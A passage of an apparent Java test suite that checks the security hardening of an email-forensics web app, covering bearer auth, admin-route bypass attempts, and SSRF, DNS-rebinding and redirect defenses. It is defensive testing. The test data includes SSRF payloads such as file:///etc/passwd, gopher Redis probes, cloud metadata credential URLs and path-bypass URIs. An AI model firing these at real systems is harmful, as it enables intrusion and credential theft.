package com.eml.analyzer.security;

import com.eml.analyzer.controller.AnalysisController;
import com.eml.analyzer.controller.GlobalApiExceptionHandler;
import com.eml.analyzer.model.AnalysisResult;
import com.eml.analyzer.model.Finding;
import com.eml.analyzer.model.LiveDnsReport;
import com.eml.analyzer.model.OriginalArtifact;
import com.eml.analyzer.model.RedirectTraceResult;
import com.eml.analyzer.security.AnalysisResourceCoordinator.LookupHandle;
import com.eml.analyzer.security.SsrfSafeUrlChecker.PinnedHttpResponse;
import com.eml.analyzer.security.SsrfSafeUrlChecker.ValidationOutcome;
import com.eml.analyzer.service.BodyAndAttachmentParserService;
import com.eml.analyzer.service.CaseManagementService;
import com.eml.analyzer.service.DnsForensicsService;
import com.eml.analyzer.service.EmlHeaderParserService;
import com.eml.analyzer.util.EmailHeaderUtils;
import com.eml.analyzer.util.IpAddressUtils;
import com.fasterxml.jackson.databind.ObjectMapper;
import jakarta.servlet.FilterChain;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.core.io.ClassPathResource;
import org.springframework.core.io.support.PropertiesLoaderUtils;
import org.springframework.http.MediaType;
import org.springframework.mock.web.MockHttpServletRequest;
import org.springframework.mock.web.MockHttpServletResponse;
import org.springframework.mock.web.MockMultipartFile;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.web.multipart.MultipartFile;

import javax.net.ssl.HandshakeCompletedListener;
import javax.net.ssl.SNIHostName;
import javax.net.ssl.SNIServerName;
import javax.net.ssl.SSLParameters;
import javax.net.ssl.SSLSession;
import javax.net.ssl.SSLSocket;
import javax.net.ssl.SSLSocketFactory;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetAddress;
import java.net.Socket;
import java.net.http.HttpHeaders;
import java.net.http.HttpResponse;
import java.nio.ByteBuffer;
import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.security.MessageDigest;
import java.util.ArrayList;
import java.util.Base64;
import java.util.HexFormat;
import java.util.List;
import java.util.Map;
import java.util.Properties;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Flow;
import java.util.concurrent.Future;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicReference;
import java.util.zip.CRC32;
import java.util.zip.Deflater;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.delete;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.multipart;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.options;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.put;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

/**
 * Comprehensive Phase 1 Security Hardening verification suite covering:
 * - 2.A Network Binding (127.0.0.1 default + isolated authenticated remote profile)
 * - 2.B SSRF, DNS Rebinding (pinned IP connection), IPv4/IPv6 bypasses, redirect revalidation, TLS SNI/Host, response size caps
 * - 2.C Local API Security (CSRF, Origin, Referer, Sec-Fetch-Site, Host rebinding, CORS preflight, security headers)
 * - 2.D File Upload, magic-byte validation, filename sanitization, path traversal, MIME structural & image pixel-flood limits
 * - 2.E HTML & Attachment Safety (script/event/external-resource neutralization while preserving forensic findings)
 */
@SpringBootTest(properties = {
        "app.data.dir=target/test-sec-data",
        "app.cases.dir=target/test-sec-cases",
        "app.reports.dir=target/test-sec-reports",
        "app.evidence.dir=target/test-sec-evidence",
        "app.config.file=target/test-sec-data/config.json",
        "app.desktop.open-browser=false",
        "app.desktop.suppress-jvm-exit=true",
        "app.enrichment.live-enabled=false"
})
@AutoConfigureMockMvc
class SecurityHardeningTest {

    @Autowired
    private MockMvc mvc;

    @Autowired
    private ObjectMapper mapper;

    @Autowired
    private EmlHeaderParserService parserService;

    @Autowired
    private BodyAndAttachmentParserService bodyParser;

    @Autowired
    private CaseManagementService caseManagementService;

    @Autowired
    private UploadSecurityValidator uploadValidator;

    @Autowired
    private ArchiveSafetyGuard archiveSafetyGuard;

    @Autowired
    private AnalysisController analysisController;

    private String fetchCsrfToken() throws Exception {
        String body = mvc.perform(get("/api/security/csrf"))
                .andExpect(status().isOk())
                .andReturn().getResponse().getContentAsString(StandardCharsets.UTF_8);
        return mapper.readTree(body).path("csrfToken").asText();
    }

    // =========================================================================
    // 2.A NETWORK BINDING & REMOTE PROFILE ISOLATION
    // =========================================================================

    @Test
    void defaultDesktopConfigurationBindsStrictlyToLoopback() throws Exception {
        Properties props = PropertiesLoaderUtils.loadProperties(new ClassPathResource("application.properties"));
        assertThat(props.getProperty("server.address")).isEqualTo("127.0.0.1");
        assertThat(props.getProperty("app.remote.enabled")).isEqualTo("false");
        assertThat(props.getProperty("server.error.include-stacktrace")).isEqualTo("never");
        assertThat(props.getProperty("app.enrichment.cleartext-geoip-enabled")).contains("false");

        Properties remoteProps = PropertiesLoaderUtils.loadProperties(new ClassPathResource("application-remote.properties"));
        assertThat(remoteProps.getProperty("app.remote.enabled")).isEqualTo("true");
        assertThat(remoteProps.getProperty("app.desktop.open-browser")).isEqualTo("false");
    }

    @Test
    void remoteProfileFailsClosedWithoutStrongTokenAndEnforcesBearerAuthAndAdminBoundaries() throws Exception {
        CsrfTokenService csrfService = new CsrfTokenService();

        // 1. Fail-closed on missing or short token (< 24 chars)
        LocalApiSecurityFilter weakFilter = new LocalApiSecurityFilter(csrfService, mapper, true, "short-token", "");
        assertThatThrownBy(weakFilter::validateConfiguration)
                .isInstanceOf(IllegalStateException.class)
                .hasMessageContaining("at least 24 characters");

        // 2. Strong 32-char token enforces Bearer authentication & blocks remote admin mutations
        String strongToken = "sec-remote-bearer-token-998877665544";
        LocalApiSecurityFilter remoteFilter = new LocalApiSecurityFilter(
                csrfService, mapper, true, strongToken, "https://soc.example.org");
        remoteFilter.validateConfiguration();

        // Missing Authorization header -> 401
        MockHttpServletRequest unauthReq = new MockHttpServletRequest("GET", "/api/cases");
        unauthReq.setRemoteAddr("203.0.113.45");
        MockHttpServletResponse unauthRes = new MockHttpServletResponse();
        AtomicBoolean chainCalled = new AtomicBoolean(false);
        FilterChain chain = (req, res) -> chainCalled.set(true);

        remoteFilter.doFilter(unauthReq, unauthRes, chain);
        assertThat(unauthRes.getStatus()).isEqualTo(401);
        assertThat(unauthRes.getHeader("WWW-Authenticate")).contains("Bearer");
        assertThat(chainCalled).isFalse();

        // Wrong Bearer token -> 401
        MockHttpServletRequest badTokenReq = new MockHttpServletRequest("GET", "/api/cases");
        badTokenReq.setRemoteAddr("203.0.113.45");
        badTokenReq.addHeader("Authorization", "Bearer wrong-token-000000000000000000000");
        MockHttpServletResponse badTokenRes = new MockHttpServletResponse();
        remoteFilter.doFilter(badTokenReq, badTokenRes, chain);
        assertThat(badTokenRes.getStatus()).isEqualTo(401);
        assertThat(chainCalled).isFalse();

        // Valid Bearer token on read/analyze API -> passes filter
        MockHttpServletRequest validReq = new MockHttpServletRequest("POST", "/api/analyze/raw");
        validReq.setRemoteAddr("203.0.113.45");
        validReq.addHeader("Authorization", "Bearer " + strongToken);
        validReq.addHeader("Origin", "https://soc.example.org");
        MockHttpServletResponse validRes = new MockHttpServletResponse();
        remoteFilter.doFilter(validReq, validRes, chain);
        assertThat(chainCalled).isTrue();

        // Remote client calling /api/shutdown or PUT /api/settings EVEN WITH valid Bearer token -> 403
        AtomicBoolean adminChainCalled = new AtomicBoolean(false);
        MockHttpServletRequest remoteShutdown = new MockHttpServletRequest("POST", "/api/shutdown");
        remoteShutdown.setRemoteAddr("203.0.113.45");
        remoteShutdown.addHeader("Authorization", "Bearer " + strongToken);
        MockHttpServletResponse remoteShutdownRes = new MockHttpServletResponse();
        remoteFilter.doFilter(remoteShutdown, remoteShutdownRes, (rq, rs) -> adminChainCalled.set(true));
        assertThat(remoteShutdownRes.getStatus()).isEqualTo(403);
        assertThat(adminChainCalled).isFalse();

        MockHttpServletRequest remoteSettings = new MockHttpServletRequest("PUT", "/api/settings");
        remoteSettings.setRemoteAddr("203.0.113.45");
        remoteSettings.addHeader("Authorization", "Bearer " + strongToken);
        MockHttpServletResponse remoteSettingsRes = new MockHttpServletResponse();
        remoteFilter.doFilter(remoteSettings, remoteSettingsRes, (rq, rs) -> adminChainCalled.set(true));
        assertThat(remoteSettingsRes.getStatus()).isEqualTo(403);
        assertThat(adminChainCalled).isFalse();

        // SEC-02 regression: GET /api/settings, matrix-parameterized URIs (/api/settings;v=1, /api;x=1/settings/),
        // and trailing slashes must also be blocked (403) for remote clients even with a valid Bearer token
        for (String blockedUri : List.of(
                "/api/settings",
                "/api/settings/",
                "/api/settings;v=1",
                "/api;bypass=1/settings;v=2",
                "/api//shutdown;x=1/"
        )) {
            for (String m : List.of("GET", "PUT", "POST")) {
                MockHttpServletRequest bypassAttempt = new MockHttpServletRequest(m, blockedUri);
                bypassAttempt.setRemoteAddr("203.0.113.45");
                bypassAttempt.addHeader("Authorization", "Bearer " + strongToken);
                MockHttpServletResponse bypassRes = new MockHttpServletResponse();
                remoteFilter.doFilter(bypassAttempt, bypassRes, (rq, rs) -> adminChainCalled.set(true));
                assertThat(bypassRes.getStatus())
                        .as("Expected 403 for remote %s %s", m, blockedUri)
                        .isEqualTo(403);
                assertThat(adminChainCalled).isFalse();
            }
        }

        // ENG-01 backend verification: same-origin browser request to remote Web UI (Origin matching scheme://Host)
        // passes Origin check when authenticated with valid Bearer token, while mismatched Origin fails (403)
        LocalApiSecurityFilter sameOriginRemoteFilter = new LocalApiSecurityFilter(
                csrfService, mapper, true, strongToken, "", 8080);
        sameOriginRemoteFilter.validateConfiguration();

        AtomicBoolean sameOriginCalled = new AtomicBoolean(false);
        MockHttpServletRequest sameOriginUiReq = new MockHttpServletRequest("POST", "/api/analyze/raw");
        sameOriginUiReq.setScheme("http");
        sameOriginUiReq.setRemoteAddr("192.168.1.44");
        sameOriginUiReq.addHeader("Host", "192.168.1.20:8080");
        sameOriginUiReq.addHeader("Origin", "http://192.168.1.20:8080");
        sameOriginUiReq.addHeader("Sec-Fetch-Site", "same-origin");
        sameOriginUiReq.addHeader("Authorization", "Bearer " + strongToken);
        MockHttpServletResponse sameOriginUiRes = new MockHttpServletResponse();
        sameOriginRemoteFilter.doFilter(sameOriginUiReq, sameOriginUiRes, (rq, rs) -> sameOriginCalled.set(true));
        assertThat(sameOriginCalled).isTrue();

        AtomicBoolean evilRemoteOriginCalled = new AtomicBoolean(false);
        MockHttpServletRequest evilRemoteOriginReq = new MockHttpServletRequest("POST", "/api/analyze/raw");
        evilRemoteOriginReq.setScheme("http");
        evilRemoteOriginReq.setRemoteAddr("192.168.1.44");
        evilRemoteOriginReq.addHeader("Host", "192.168.1.20:8080");
        evilRemoteOriginReq.addHeader("Origin", "http://192.168.1.20:3000");
        evilRemoteOriginReq.addHeader("Authorization", "Bearer " + strongToken);
        MockHttpServletResponse evilRemoteOriginRes = new MockHttpServletResponse();
        sameOriginRemoteFilter.doFilter(evilRemoteOriginReq, evilRemoteOriginRes, (rq, rs) -> evilRemoteOriginCalled.set(true));
        assertThat(evilRemoteOriginRes.getStatus()).isEqualTo(403);
        assertThat(evilRemoteOriginCalled).isFalse();
    }

    @Test
    void remoteWebUiServesInMemoryBearerAuthWithoutPersistentBrowserStorageAndDockerfileRunsVerify() throws Exception {
        // 1. Static UI assets expose in-memory Bearer authentication controls without ANY persistent browser storage
        String indexHtml = mvc.perform(get("/index.html"))
                .andExpect(status().isOk())
                .andReturn().getResponse().getContentAsString(StandardCharsets.UTF_8);
        assertThat(indexHtml)
                .contains("id=\"remoteAuthModal\"")
                .contains("id=\"remoteBearerInput\"")
                .contains("type=\"password\"")
                .contains("id=\"remoteAuthBtn\"")
                .contains("id=\"clearRemoteTokenBtn\"");

        String appJs = mvc.perform(get("/app.js"))
                .andExpect(status().isOk())
                .andReturn().getResponse().getContentAsString(StandardCharsets.UTF_8);
        assertThat(appJs)
                .contains("remoteBearerToken: null")
                .contains("headers.set(\"Authorization\", \"Bearer \" + state.remoteBearerToken)")
                .contains("handleRemoteAuthRequired")
                .doesNotContain("localStorage.")
                .doesNotContain("sessionStorage.")
                .doesNotContain("window.localStorage")
                .doesNotContain("window.sessionStorage")
                .doesNotContain("indexedDB.");

        // 2. Remote browser bootstrap flow: GET /index.html succeeds unauthenticated (200),
        //    initial GET /api/cases returns 401 WWW-Authenticate: Bearer, and authenticated requests succeed
        CsrfTokenService csrfService = new CsrfTokenService();
        String token = "remote-ui-verified-bearer-token-2026";
        LocalApiSecurityFilter remoteFilter = new LocalApiSecurityFilter(
                csrfService, mapper, true, token, "", 8080);
        remoteFilter.validateConfiguration();

        AtomicBoolean staticChain = new AtomicBoolean(false);
        MockHttpServletRequest uiLoad = new MockHttpServletRequest("GET", "/index.html");
        uiLoad.setRemoteAddr("10.20.30.40");
        uiLoad.addHeader("Host", "forensics.internal:8080");
        MockHttpServletResponse uiLoadRes = new MockHttpServletResponse();
        remoteFilter.doFilter(uiLoad, uiLoadRes, (rq, rs) -> staticChain.set(true));
        assertThat(staticChain).isTrue();
        assertThat(uiLoadRes.getStatus()).isEqualTo(200);

        AtomicBoolean unauthApiChain = new AtomicBoolean(false);
        MockHttpServletRequest initialCases = new MockHttpServletRequest("GET", "/api/cases");
        initialCases.setRemoteAddr("10.20.30.40");
        initialCases.addHeader("Host", "forensics.internal:8080");
        MockHttpServletResponse initialCasesRes = new MockHttpServletResponse();
        remoteFilter.doFilter(initialCases, initialCasesRes, (rq, rs) -> unauthApiChain.set(true));
        assertThat(unauthApiChain).isFalse();
        assertThat(initialCasesRes.getStatus()).isEqualTo(401);
        assertThat(initialCasesRes.getHeader("WWW-Authenticate")).contains("Bearer");

        AtomicBoolean authedApiChain = new AtomicBoolean(false);
        MockHttpServletRequest authedCases = new MockHttpServletRequest("GET", "/api/cases");
        authedCases.setRemoteAddr("10.20.30.40");
        authedCases.addHeader("Host", "forensics.internal:8080");
        authedCases.addHeader("Authorization", "Bearer " + token);
        MockHttpServletResponse authedCasesRes = new MockHttpServletResponse();
        remoteFilter.doFilter(authedCases, authedCasesRes, (rq, rs) -> authedApiChain.set(true));
        assertThat(authedApiChain).isTrue();

        // 3. Dockerfile executes full verification (no -DskipTests) and runs java via exec as PID 1
        Path dockerfilePath = Path.of("Dockerfile");
        if (java.nio.file.Files.exists(dockerfilePath)) {
            String dockerfile = java.nio.file.Files.readString(dockerfilePath, StandardCharsets.UTF_8);
            assertThat(dockerfile)
                    .contains("COPY test-samples ./test-samples")
                    .contains("RUN mvn -B clean verify")
                    .doesNotContain("-DskipTests")
                    .contains("exec java $JAVA_OPTS -jar /app/app.jar");
        }
    }

    // =========================================================================
    // 2.B SSRF PROTECTION, DNS REBINDING, REDIRECTS, IPV6, TLS SNI & SIZE CAPS
    // =========================================================================

    @ParameterizedTest
    @ValueSource(strings = {
            "file:///etc/passwd",
            "file:///C:/Windows/win.ini",
            "ftp://93.184.216.34/payload.bin",
            "gopher://127.0.0.1:6379/_INFO",
            "dict://127.0.0.1:11211/stat",
            "javascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "ldap://127.0.0.1:389/dc=example",
            "http://user:password@93.184.216.34/secret"
    })
    void ssrfRejectsDisallowedSchemesAndEmbeddedCredentials(String unsafeUrl) {
        AtomicInteger dnsCalls = new AtomicInteger();
        SsrfSafeUrlChecker checker = new SsrfSafeUrlChecker(
                host -> {
                    dnsCalls.incrementAndGet();
                    return new InetAddress[]{InetAddress.getByAddress(host, new byte[]{93, (byte) 184, (byte) 216, 34})};
                },
                (addr, port, timeout) -> {
                    throw new AssertionError("SocketConnector must never be invoked for unsafe URL: " + unsafeUrl);
                },
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );

        ValidationOutcome outcome = checker.validateTargetUrl(unsafeUrl);
        assertThat(outcome.allowed()).isFalse();
        assertThat(dnsCalls.get()).isZero();
    }

    @ParameterizedTest
    @ValueSource(strings = {
            // IPv4 loopback, unspecified, RFC1918, link-local, cloud metadata, CGNAT, TEST-NET, multicast, broadcast
            "http://127.0.0.1/admin",
            "http://127.255.255.254:8080/api",
            "http://0.0.0.0/",
            "http://10.0.0.1/",
            "http://172.16.0.1/",
            "http://172.31.255.254/",
            "http://192.168.1.1/",
            "http://169.254.169.254/latest/meta-data/",
            "http://100.64.0.1/",
            "http://100.100.100.200/latest/meta-data/",
            "http://192.0.2.10/",
            "http://198.18.0.5/",
            "http://224.0.0.1/",
            "http://240.0.0.1/",
            "http://255.255.255.255/",
            // Internal / cloud metadata hostnames
            "http://localhost:8080/api/cases",
            "http://sub.localhost/test",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://printer.local/",
            "http://intranet.internal/",
            // IPv6 loopback, unspecified, link-local, zone-id, ULA, AWS IPv6 IMDS, IPv4-mapped, IPv4-compatible, SIIT, NAT64, 6to4, Teredo, doc, discard
            "http://[::1]:8080/",
            "http://[::]/",
            "http://[fe80::1]/",
            "http://[fe80::1%25eth0]/",
            "http://[fc00::1]/",
            "http://[fd00:ec2::254]/latest/meta-data/",
            "http://[::ffff:127.0.0.1]/",
            "http://[::ffff:169.254.169.254]/",
            "http://[::ffff:10.0.0.1]/",
            "http://[::127.0.0.1]/",
            "http://[::ffff:0:192.168.1.1]/",
            "http://[64:ff9b::169.254.169.254]/",
            "http://[64:ff9b:1::1]/",
            "http://[2002:7f00:0001::1]/",
            "http://[2002:a9fe:a9fe::1]/",
            "http://[2001:0000:4136:e378:8000:63bf:3fff:fdd2]/",
            "http://[2001:db8::1]/",
            "http://[100::1]/"
    })
    void ssrfBlocksAllIpv4AndIpv6PrivateLoopbackMetadataAndTransitionRanges(String blockedUrl) {
        SsrfSafeUrlChecker checker = new SsrfSafeUrlChecker(
                host -> {
                    if (!IpAddressUtils.isIpLiteral(host)) {
                        throw new AssertionError("Offline unit test must block hostname before external DNS lookup: " + host);
                    }
                    return InetAddress.getAllByName(host);
                },
                (addr, port, timeout) -> {
                    throw new AssertionError("Socket must never connect to blocked address: " + blockedUrl);
                },
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );

        ValidationOutcome outcome = checker.validateTargetUrl(blockedUrl);
        assertThat(outcome.allowed()).as("Expected SSRF block for %s", blockedUrl).isFalse();

        RedirectTraceResult trace = checker.traceRedirects(blockedUrl, false);
        assertThat(trace.ssrfBlocked()).as("Expected traceRedirects ssrfBlocked=true for %s", blockedUrl).isTrue();
    }

    @Test
    void ssrfBlocksMultiRecordDnsPoisoningWhenAnyResolvedAddressIsInternal() throws Exception {
        InetAddress publicIp = InetAddress.getByAddress("dual.example.com", new byte[]{93, (byte) 184, (byte) 216, 34});
        InetAddress privateIp = InetAddress.getByAddress("dual.example.com", new byte[]{10, 0, 0, 42});

        SsrfSafeUrlChecker checker = new SsrfSafeUrlChecker(
                host -> new InetAddress[]{publicIp, privateIp},
                (addr, port, timeout) -> {
                    throw new AssertionError("Socket must not connect when any DNS record is private");
                },
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );

        ValidationOutcome outcome = checker.validateTargetUrl("http://dual.example.com/login");
        assertThat(outcome.allowed()).isFalse();
        assertThat(outcome.blockReason()).contains("10.0.0.42");
    }

    @Test
    void dnsRebindingPreventedViaSingleResolutionAndPinnedIpConnection() throws Exception {
        // Simulates a malicious TTL=0 DNS server returning public 93.184.216.34 on lookup #1 and 127.0.0.1 on lookup #2
        AtomicInteger dnsLookups = new AtomicInteger(0);
        List<InetAddress> connectedIps = new ArrayList<>();
        ByteArrayOutputStream capturedRequestBytes = new ByteArrayOutputStream();

        SsrfSafeUrlChecker.DnsResolver rebindingDns = host -> {
            int call = dnsLookups.incrementAndGet();
            if (call == 1) {
                return new InetAddress[]{InetAddress.getByAddress(host, new byte[]{93, (byte) 184, (byte) 216, 34})};
            }
            return new InetAddress[]{InetAddress.getByAddress(host, new byte[]{127, 0, 0, 1})};
        };

        // 1. Single-hop GET: must resolve DNS ONCE and connect directly to the validated 93.184.216.34 bytes
        SsrfSafeUrlChecker singleHopChecker = new SsrfSafeUrlChecker(
                rebindingDns,
                (pinnedAddr, port, timeout) -> {
                    connectedIps.add(pinnedAddr);
                    String rawResp = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK";
                    return new FakeConnectedSocket(pinnedAddr, rawResp.getBytes(StandardCharsets.ISO_8859_1), capturedRequestBytes);
                },
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );

        PinnedHttpResponse resp = singleHopChecker.fetchGetSafely("http://rebind.attacker.example:8080/payload", Map.of(), 4096);
        assertThat(resp.statusCode()).isEqualTo(200);
        assertThat(resp.body()).isEqualTo("OK");
        assertThat(dnsLookups.get()).isEqualTo(1);
        assertThat(connectedIps).hasSize(1);
        assertThat(connectedIps.get(0).getHostAddress()).isEqualTo("93.184.216.34");
        assertThat(capturedRequestBytes.toString(StandardCharsets.ISO_8859_1))
                .contains("GET /payload HTTP/1.1\r\n")
                .contains("Host: rebind.attacker.example:8080\r\n");

        // 2. Two-hop redirect back to the SAME hostname where hop #2 DNS rebinds to 127.0.0.1:
        // Hop #1 connects to 93.184.216.34; Hop #2 re-resolves, sees 127.0.0.1, and blocks BEFORE opening a second socket!
        dnsLookups.set(0);
        connectedIps.clear();
        SsrfSafeUrlChecker redirectRebindChecker = new SsrfSafeUrlChecker(
                rebindingDns,
                (pinnedAddr, port, timeout) -> {
                    connectedIps.add(pinnedAddr);
                    String redirectResp = "HTTP/1.1 302 Found\r\nLocation: http://rebind.attacker.example/internal-admin\r\nContent-Length: 0\r\n\r\n";
                    return new FakeConnectedSocket(pinnedAddr, redirectResp.getBytes(StandardCharsets.ISO_8859_1), new ByteArrayOutputStream());
                },
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );

        RedirectTraceResult trace = redirectRebindChecker.traceRedirects("http://rebind.attacker.example/start", false);
        assertThat(trace.ssrfBlocked()).isTrue();
        assertThat(dnsLookups.get()).isEqualTo(2);
        assertThat(connectedIps).hasSize(1); // Socket opened ONLY for hop 1 (93.184.216.34), NEVER for hop 2 (127.0.0.1)!
        assertThat(connectedIps.get(0).getHostAddress()).isEqualTo("93.184.216.34");
    }

    @Test
    void redirectChainsBlockCloudMetadataUnsafeRedirectSchemesAndExcessiveHops() {
        SsrfSafeUrlChecker.DnsResolver publicDns = host ->
                new InetAddress[]{InetAddress.getByAddress(host, new byte[]{93, (byte) 184, (byte) 216, 34})};

        // 1. Public hop redirecting to AWS Cloud Metadata 169.254.169.254
        AtomicInteger metadataConnections = new AtomicInteger();
        SsrfSafeUrlChecker toMetadata = new SsrfSafeUrlChecker(
                host -> "169.254.169.254".equals(host)
                        ? new InetAddress[]{InetAddress.getByAddress(new byte[]{(byte) 169, (byte) 254, (byte) 169, (byte) 254})}
                        : publicDns.resolveAll(host),
                (pinnedAddr, port, timeout) -> {
                    metadataConnections.incrementAndGet();
                    String resp = "HTTP/1.1 302 Found\r\nLocation: http://169.254.169.254/latest/meta-data/iam/security-credentials/\r\n\r\n";
                    return new FakeConnectedSocket(pinnedAddr, resp.getBytes(StandardCharsets.ISO_8859_1), new ByteArrayOutputStream());
                },
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );
        RedirectTraceResult metaTrace = toMetadata.traceRedirects("http://shortener.example/abc", false);
        assertThat(metaTrace.ssrfBlocked()).isTrue();
        assertThat(metadataConnections.get()).isEqualTo(1);

        // 2. Public hop redirecting to unsafe file:// scheme
        SsrfSafeUrlChecker toFileScheme = new SsrfSafeUrlChecker(
                publicDns,
                (pinnedAddr, port, timeout) -> {
                    String resp = "HTTP/1.1 301 Moved\r\nLocation: file:///etc/shadow\r\n\r\n";
                    return new FakeConnectedSocket(pinnedAddr, resp.getBytes(StandardCharsets.ISO_8859_1), new ByteArrayOutputStream());
                },
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );
        RedirectTraceResult schemeTrace = toFileScheme.traceRedirects("http://shortener.example/file", false);
        assertThat(schemeTrace.ssrfBlocked()).isTrue();
        assertThat(schemeTrace.error()).contains("Blocked unsafe redirect scheme");

        // 3. Infinite redirect loop capped at MAX_REDIRECTS (5)
        AtomicInteger loopConnections = new AtomicInteger();
        SsrfSafeUrlChecker loopChecker = new SsrfSafeUrlChecker(
                publicDns,
                (pinnedAddr, port, timeout) -> {
                    int n = loopConnections.incrementAndGet();
                    String resp = "HTTP/1.1 302 Found\r\nLocation: http://shortener.example/hop" + n + "\r\n\r\n";
                    return new FakeConnectedSocket(pinnedAddr, resp.getBytes(StandardCharsets.ISO_8859_1), new ByteArrayOutputStream());
                },
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );
        RedirectTraceResult loopTrace = loopChecker.traceRedirects("http://shortener.example/hop0", false);
        assertThat(loopConnections.get()).isEqualTo(SsrfSafeUrlChecker.MAX_REDIRECTS + 1);
        assertThat(loopTrace.error()).contains("Maximum redirect limit");
    }

    @Test
    void httpsPinnedTransportPreservesTlsHostnameVerificationSniAndHostHeader() throws Exception {
        AtomicReference<InetAddress> tcpConnectedIp = new AtomicReference<>();
        AtomicReference<String> tlsPeerHost = new AtomicReference<>();
        AtomicReference<SSLParameters> appliedSslParams = new AtomicReference<>();
        AtomicBoolean handshakeStarted = new AtomicBoolean(false);
        ByteArrayOutputStream requestCapture = new ByteArrayOutputStream();

        SSLSocketFactory spySslFactory = new InspectingSslSocketFactory(
                "HTTP/1.1 200 OK\r\nContent-Length: 13\r\n\r\n{\"rdap\":true}".getBytes(StandardCharsets.ISO_8859_1),
                requestCapture,
                tlsPeerHost,
                appliedSslParams,
                handshakeStarted
        );

        SsrfSafeUrlChecker checker = new SsrfSafeUrlChecker(
                host -> new InetAddress[]{InetAddress.getByAddress(host, new byte[]{93, (byte) 184, (byte) 216, 34})},
                (pinnedAddr, port, timeout) -> {
                    tcpConnectedIp.set(pinnedAddr);
                    return new FakeConnectedSocket(pinnedAddr, new byte[0], new ByteArrayOutputStream());
                },
                spySslFactory
        );

        PinnedHttpResponse response = checker.fetchGetSafely(
                "https://rdap.example.org/domain/example.org",
                Map.of("Accept", "application/rdap+json"),
                4096
        );

        assertThat(response.statusCode()).isEqualTo(200);
        assertThat(tcpConnectedIp.get().getHostAddress()).isEqualTo("93.184.216.34");
        assertThat(tlsPeerHost.get()).isEqualTo("rdap.example.org");
        assertThat(handshakeStarted.get()).isTrue();
        assertThat(appliedSslParams.get().getEndpointIdentificationAlgorithm()).isEqualTo("HTTPS");
        List<SNIServerName> sniNames = appliedSslParams.get().getServerNames();
        assertThat(sniNames).containsExactly(new SNIHostName("rdap.example.org"));
        assertThat(requestCapture.toString(StandardCharsets.ISO_8859_1))
                .contains("GET /domain/example.org HTTP/1.1\r\n")
                .contains("Host: rdap.example.org\r\n");
    }

    @Test
    void responseSizeLimitsAbortOversizedResponsesInPinnedTransportAndHttpClientSubscriber() throws Exception {
        SsrfSafeUrlChecker.DnsResolver publicDns = host ->
                new InetAddress[]{InetAddress.getByAddress(host, new byte[]{93, (byte) 184, (byte) 216, 34})};

        // 1. Oversized Content-Length rejected immediately
        SsrfSafeUrlChecker bigContentLength = new SsrfSafeUrlChecker(
                publicDns,
                (addr, port, timeout) -> new FakeConnectedSocket(
                        addr,
                        "HTTP/1.1 200 OK\r\nContent-Length: 9999999\r\n\r\nAAAA".getBytes(StandardCharsets.ISO_8859_1),
                        new ByteArrayOutputStream()),
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );
        assertThatThrownBy(() -> bigContentLength.fetchGetSafely("http://public.example/huge", Map.of(), 1024))
                .isInstanceOf(IOException.class)
                .hasMessageContaining("exceeds limit");

        // 2. Oversized streaming EOF body without Content-Length aborted at maxBodyBytes
        byte[] streamingFlood = ("HTTP/1.1 200 OK\r\n\r\n" + "X".repeat(2048)).getBytes(StandardCharsets.ISO_8859_1);
        SsrfSafeUrlChecker bigStream = new SsrfSafeUrlChecker(
                publicDns,
                (addr, port, timeout) -> new FakeConnectedSocket(addr, streamingFlood, new ByteArrayOutputStream()),
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );
        assertThatThrownBy(() -> bigStream.fetchGetSafely("http://public.example/stream", Map.of(), 512))
                .isInstanceOf(IOException.class)
                .hasMessageContaining("exceeded safety limit");

        // 3. BoundedHttpClientUtils subscriber aborts oversized upstream Flow chunks
        HttpResponse.BodySubscriber<String> sub = BoundedHttpClientUtils.boundedString(128)
                .apply(new HttpResponse.ResponseInfo() {
                    @Override public int statusCode() { return 200; }
                    @Override public HttpHeaders headers() { return HttpHeaders.of(Map.of(), (a, b) -> true); }
                    @Override public java.net.http.HttpClient.Version version() { return java.net.http.HttpClient.Version.HTTP_1_1; }
                });
        AtomicBoolean cancelled = new AtomicBoolean(false);
        sub.onSubscribe(new Flow.Subscription() {
            @Override public void request(long n) {}
            @Override public void cancel() { cancelled.set(true); }
        });
        sub.onNext(List.of(ByteBuffer.wrap(new byte[256])));
        assertThat(cancelled.get()).isTrue();
